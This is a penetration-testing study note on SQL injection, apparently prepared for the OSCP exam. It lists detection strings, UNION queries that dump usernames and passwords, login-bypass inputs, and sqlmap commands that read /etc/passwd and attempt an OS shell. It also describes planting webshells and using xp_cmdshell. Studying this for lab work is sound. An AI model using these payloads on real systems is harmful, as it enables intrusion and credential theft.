---
tags: [web]
---
# SQL Injection

> Making the database interpret your input as SQL. Leads to auth bypass, data theft (creds!), file read/write,
> and sometimes full RCE.
> Related: [[Web MOC]] · [[Authentication Attacks]] · [[1433 - MSSQL]] · [[3306 - MySQL]] · [[Password Attacks MOC]]

## The mechanism
The app builds a SQL query by concatenating your input:
```
SELECT * FROM users WHERE name = '<your input>';
```
If you send `' OR '1'='1`, the query becomes `... WHERE name = '' OR '1'='1'` — always true. You've changed the
query's *logic*, not just its data. Every SQLi technique is a variation on "break out of the string/context and
add my own SQL."

## Step 1 — detect
Put breaking characters into every parameter (URL params, form fields, headers, cookies) and watch for errors
or behaviour changes:
```
'      "      `      ')      ';--      ' OR 1=1-- -
```
- **Error appears** (SQL syntax error) → error-based, easiest.
- **Page changes** on `' OR 1=1-- -` vs `' AND 1=2-- -` → boolean-based blind.
- **Delay** on `' OR SLEEP(5)-- -` → time-based blind.
Comment syntax by DB: `-- -` (space after!), `#` (MySQL), `/*...*/`.

## Step 2 — identify the DB & column count (UNION path)
```sql
' ORDER BY 1-- -    ' ORDER BY 2-- -   ...   -- increment until it errors → column count
' UNION SELECT 1,2,3-- -                     -- find which columns print (reflect)
' UNION SELECT @@version,database(),user()-- -   -- MySQL fingerprint into a reflected column
```
DB fingerprints: `@@version` (MySQL/MSSQL), `version()` (Postgres/MySQL), `banner` (Oracle).

## Step 3 — extract data
```sql
-- MySQL: list tables then columns via information_schema
' UNION SELECT table_name,2 FROM information_schema.tables-- -
' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT username,password FROM users-- -
```
Dump the users table → crack the hashes → reuse everywhere. → [[Password Attacks MOC]]

## Auth bypass (login forms)
```
Username: admin'-- -
Username: ' OR 1=1-- -
Password: anything
```
Turns the password check into a tautology or comments it out. → [[Authentication Attacks]]

## sqlmap (automate — but understand it first)
```bash
sqlmap -u 'http://box.htb/item?id=1' --batch --dbs           # detect + list DBs
sqlmap -r request.txt --batch --dump -D appdb -T users        # dump a table (use a saved Burp request)
sqlmap -r request.txt --batch --os-shell                      # attempt RCE (MSSQL xp_cmdshell / stacked)
sqlmap -r request.txt --file-read=/etc/passwd                 # read files (FILE priv)
```
- Save the raw request from Burp to `request.txt` and use `-r` — handles cookies/auth/POST for you.
- **OSCP note:** sqlmap is allowed (it's not Metasploit), but you must still *understand* the injection and be
  able to do the core steps by hand. Examiners want to see you know *why* it works.

## Escalating SQLi to the OS
- **MSSQL** → `xp_cmdshell` (stacked queries) → shell as SQL service acct. → [[1433 - MSSQL]]
- **MySQL** → `INTO OUTFILE` a webshell into web root (need FILE + known writable path). → [[3306 - MySQL]]
- **Postgres** → `COPY ... FROM PROGRAM`. → [[5432 - PostgreSQL]]
- Any DB → read files (`LOAD_FILE`, `OPENROWSET BULK`), including source code with more creds.

## Injection types recap
- **In-band / UNION** — results returned in the page. Easiest.
- **Error-based** — coax data into error messages.
- **Blind boolean** — infer bit-by-bit from true/false page differences.
- **Blind time** — infer from response delays (`SLEEP`/`WAITFOR DELAY`). Slowest; let sqlmap grind it.

## Pitfalls  #rabbit-hole
- Testing only the obvious `id` param — try **every** input incl. `Cookie`, `User-Agent`, `Referer`, JSON fields.
- Wrong comment style for the DB → false "not injectable." Try `-- -`, `#`, `/**/`.
- WAF/filters → try encoding, case variation, inline comments; sqlmap `--tamper`.
- Forgetting that the point is usually **the creds in the users table**, not the injection itself.
